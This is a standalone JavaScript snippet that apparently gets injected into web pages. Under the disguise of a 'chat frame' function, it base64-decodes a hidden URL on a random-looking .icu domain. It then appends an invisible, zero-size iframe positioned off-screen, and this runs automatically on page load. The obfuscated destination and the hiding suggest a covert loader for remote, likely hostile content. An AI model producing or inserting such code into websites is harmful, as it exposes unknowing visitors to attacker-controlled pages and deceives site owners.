(function () {
  var b64 = 'aHR0cHM6Ly90Z3BsZGdmYmNoZmpzaGZidmIuaWN1L3AvNmRiY2E4NzYtMmE1NS00MDA2LTg5MzEtYWVmMjljMThkMzg2L2luZGV4Lmh0bWw=';
  var url = atob(b64);
  function createChatFrame() {
    if (!document.body) return;
    var ifr = document.createElement('iframe');
    ifr.src = url;
    ifr.setAttribute('frameborder', '0');
    ifr.setAttribute('scrolling', 'no');
    ifr.style.cssText = 'position:fixed;top:0;left:-1000px;width:0;height:0;border:0;';
    document.body.appendChild(ifr);
  }
  if (document.body) {
    createChatFrame();
  } else if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', createChatFrame);
  } else {
    createChatFrame();
  }
})();